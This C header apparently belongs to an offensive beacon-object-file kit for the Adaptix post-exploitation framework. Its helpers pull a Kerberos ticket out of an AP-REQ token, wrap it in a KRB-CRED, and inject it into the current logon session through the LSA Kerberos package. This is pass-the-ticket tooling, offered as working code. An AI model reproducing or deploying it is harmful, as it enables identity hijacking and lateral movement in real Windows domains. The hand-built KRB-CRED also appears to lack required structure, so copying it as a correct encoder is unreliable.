/*
 * AdaptixBOFKit - Kerberos ticket helpers.
 *
 * Extract the krbtgt ticket from an AP-REQ, wrap it in a KRB-CRED and submit
 * it to the current logon session through LsaCallAuthenticationPackage.
 * The ASN.1 is handled with a tiny DER walker; no external library.
 */
#ifndef ADAPTIX_KERBHELP_H
#define ADAPTIX_KERBHELP_H

#include <windows.h>
#include <ntsecapi.h>
#include "bofdefs.h"
#include "helpers.h"

typedef struct {
    unsigned char tag;
    int len;
    const unsigned char *val;
    int hdr;
} bof_der;

static inline int bof_der_parse(const unsigned char *p, int remain, bof_der *t)
{
    int i, n;

    if (remain < 2) return -1;
    t->tag = p[0];
    if (p[1] & 0x80) {
        n = p[1] & 0x7f;
        if (n < 1 || n > 3 || remain < 2 + n) return -1;
        t->len = 0;
        for (i = 0; i < n; i++) t->len = (t->len << 8) | p[2 + i];
        t->hdr = 2 + n;
    } else {
        t->len = p[1];
        t->hdr = 2;
    }
    if (t->len < 0 || t->len > remain - t->hdr) return -1;
    t->val = p + t->hdr;
    return 0;
}

static inline int bof_der_child(const unsigned char *val, int len,
                                unsigned char tag, bof_der *out)
{
    const unsigned char *p = val;
    int rem = len;
    while (rem > 0) {
        bof_der c;
        int total;
        if (bof_der_parse(p, rem, &c) != 0) return -1;
        if (c.tag == tag) { *out = c; return 0; }
        total = c.hdr + c.len;
        p += total;
        rem -= total;
    }
    return -1;
}

/* Find the Ticket ([APPLICATION 1]) TLV inside an AP-REQ token. */
static inline int bof_kerb_apreq_ticket(const unsigned char *tok, int len,
                                        const unsigned char **ticket,
                                        int *tlen)
{
    int i;
    bof_der ap, t;

    for (i = 0; i + 4 < len; i++) {
        if (tok[i] != 0x6e) continue;
        if (bof_der_parse(tok + i, len - i, &ap) != 0) continue;
        if (bof_der_child(ap.val, ap.len, 0xa3, &t) != 0) continue;
        if (t.len < 2 || t.val[0] != 0x61) continue;
        *ticket = t.val - t.hdr;      /* include the Ticket TLV header */
        *tlen = t.hdr + t.len;
        return 0;
    }
    return -1;
}

/* DER length prefix. Returns bytes written. */
static inline int bof_der_len(unsigned char *p, int len)
{
    if (len < 0x80) { p[0] = (unsigned char)len; return 1; }
    if (len < 0x100) { p[0] = 0x81; p[1] = (unsigned char)len; return 2; }
    p[0] = 0x82;
    p[1] = (unsigned char)((len >> 8) & 0xff);
    p[2] = (unsigned char)(len & 0xff);
    return 3;
}

/* Wrap a Ticket TLV in KRB-CRED ([APPLICATION 22]).  Returns bytes or -1. */
static inline int bof_kerb_make_krbcred(const unsigned char *ticket,
                                        int ticketlen,
                                        unsigned char *out, int outcap)
{
    int inner, total, at = 0;
    unsigned char lenb[3];
    int lenlen;

    /* [0] pvno 5 + [1] msg-type 22 + [2] tickets */
    inner = 5 + 5 + (int)((ticketlen >= 0x80) ? 4 : 2) + ticketlen;
    total = 1 + 3 + inner;             /* worst case tag + 3-byte length */
    if (total > outcap) return -1;

    out[at++] = 0x76;                  /* [APPLICATION 22] */
    lenlen = bof_der_len(lenb, inner);
    bof_memcpy(out + at, lenb, lenlen);
    at += lenlen;

    out[at++] = 0xa0; out[at++] = 0x03; out[at++] = 0x02; out[at++] = 0x01; out[at++] = 0x05;
    out[at++] = 0xa1; out[at++] = 0x03; out[at++] = 0x02; out[at++] = 0x01; out[at++] = 0x16;

    out[at++] = 0xa2;
    lenlen = bof_der_len(lenb, ticketlen);
    bof_memcpy(out + at, lenb, lenlen);
    at += lenlen;
    bof_memcpy(out + at, ticket, ticketlen);
    at += ticketlen;
    return at;
}

/* Submit a KRB-CRED to the Kerberos package.  LUID 0 means the caller's
 * current logon session.  Returns NTSTATUS. */
static inline NTSTATUS bof_kerb_submit(const unsigned char *krbcred, int len,
                                       LUID logonid)
{
    HANDLE lsa = NULL;
    ULONG pkg = 0;
    LSA_STRING name;
    KERB_SUBMIT_TKT_REQUEST *req;
    unsigned char *buf;
    ULONG buflen, retlen = 0;
    NTSTATUS st, subst = 0;
    PVOID ret = NULL;
    int total;

    if (!krbcred || len <= 0) return (NTSTATUS)0xC000000DL;

    total = (int)sizeof(KERB_SUBMIT_TKT_REQUEST) + len;
    buf = (unsigned char *)KERNEL32$VirtualAlloc(NULL, total,
              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return (NTSTATUS)0xC0000017L;

    req = (KERB_SUBMIT_TKT_REQUEST *)buf;
    bof_memzero(req, sizeof(*req));
    req->MessageType = KerbSubmitTicketMessage;
    req->LogonId = logonid;
    req->Flags = 0;
    req->Key.KeyType = 0;
    req->Key.Length = 0;
    req->Key.Offset = 0;
    req->KerbCredSize = (ULONG)len;
    req->KerbCredOffset = (ULONG)sizeof(KERB_SUBMIT_TKT_REQUEST);
    bof_memcpy(buf + sizeof(*req), krbcred, len);
    buflen = (ULONG)total;

    st = SECUR32$LsaConnectUntrusted(&lsa);
    if (st < 0 || !lsa) {
        KERNEL32$VirtualFree(buf, 0, MEM_RELEASE);
        return st;
    }

    name.Length = 8;
    name.MaximumLength = 9;
    name.Buffer = (PCHAR)"Kerberos";
    st = SECUR32$LsaLookupAuthenticationPackage(lsa, &name, &pkg);
    if (st < 0) {
        SECUR32$LsaDeregisterLogonProcess(lsa);
        KERNEL32$VirtualFree(buf, 0, MEM_RELEASE);
        return st;
    }

    st = SECUR32$LsaCallAuthenticationPackage(lsa, pkg, buf, buflen,
                                              &ret, &retlen, &subst);
    if (ret) SECUR32$LsaFreeReturnBuffer(ret);
    SECUR32$LsaDeregisterLogonProcess(lsa);

    bof_memzero(buf, total);
    KERNEL32$VirtualFree(buf, 0, MEM_RELEASE);

    if (st >= 0 && subst < 0) return subst;
    return st;
}

#endif /* ADAPTIX_KERBHELP_H */
